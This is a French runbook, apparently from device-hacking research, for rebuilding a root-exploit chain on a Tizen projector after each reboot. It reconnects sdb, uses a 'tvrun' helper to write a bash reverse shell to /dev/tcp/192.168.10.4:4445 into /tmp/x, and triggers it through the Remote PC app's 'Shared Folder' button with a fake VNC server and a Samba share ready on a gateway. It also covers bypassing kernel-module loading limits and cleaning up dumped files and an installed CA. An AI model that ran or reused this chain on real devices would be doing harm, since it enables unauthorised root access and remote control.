# 04 — Refaire la chaîne après un reboot du projecteur

Un reboot efface : le shell root, `/tmp/x`, `/tmp/ro`, les modules chargés, nos
modifications RAM. `/opt` reste (eMMC).

## Pré-requis côté passerelle (192.168.10.4)

- `smbd` actif (partage `shared6`), ufw autorise 445 depuis 192.168.10.242
- serveur VNC factice en écoute sur 5900 (`fakevnc25.py`)
- `nc -lvnp 4445` **dans un PTY** (pas de redirection de sortie)

## Étapes

1. **Attendre le boot** (ping OK, port 26101 ouvert) puis reconnecter sdb :
   ```bash
   S=/root/.openclaw/workspace/projects/sdb-termux/bin/sdb
   $S connect 192.168.10.242:26101
   $S devices      # doit lister 192.168.10.242:26101 device
   ```
2. **Recréer `/tmp/x`** (via tvrun, uid 901) :
   ```bash
   cd /root/.openclaw/workspace/projects/lsp9t-fw
   python3 tvrun.py 'printf %s "bash -i >& /dev/tcp/192.168.10.4/4445 0>&1 &" > /tmp/x; chmod 644 /tmp/x'
   ```
3. **Lancer Remote PC** :
   ```bash
   python3 tvrun.py 'app_launcher -s org.tizen.remotepc'
   ```
4. **À l'écran : cliquer « Shared Folder »** → le shell root arrive sur le listener 4445.
5. **Après le retour du prompt** :
   ```bash
   id
   mkdir -p /tmp/ro; mount --bind /opt /tmp/ro; mount -o remount,bind,ro /tmp/ro
   dmesg | grep GetEARCState | tail -1
   ```

## Dépannage

| symptôme | cause / solution |
|---|---|
| `sdb devices` vide | refaire `sdb connect 192.168.10.242:26101` (le reboot coupe sdb) |
| tvrun ne rend rien | sdb pas reconnecté / TV pas encore assez démarrée |
| le listener ne voit rien | le clic « Shared Folder » n'a pas eu lieu (bouton visible seulement avant connexion) |
| `insmod` : Operation not permitted | inode empoisonné → copie sous un nom neuf + mprot PROT_EXEC |
| shell figé après insmod | module sans `-DHAVE_JUMP_LABEL` → power-cycle |

## Nettoyage (fin de session)

- supprimer `/opt/pgdump*`, `/opt/pgsum*`, `/opt/scanram`, `/opt/op*.ko`, `/opt/pw*`, …
- supprimer la CA `/opt/etc/ssl/certs/1e19e451.0`
- côté passerelle : enlever la règle ufw 445 et le partage `shared6` si plus utiles
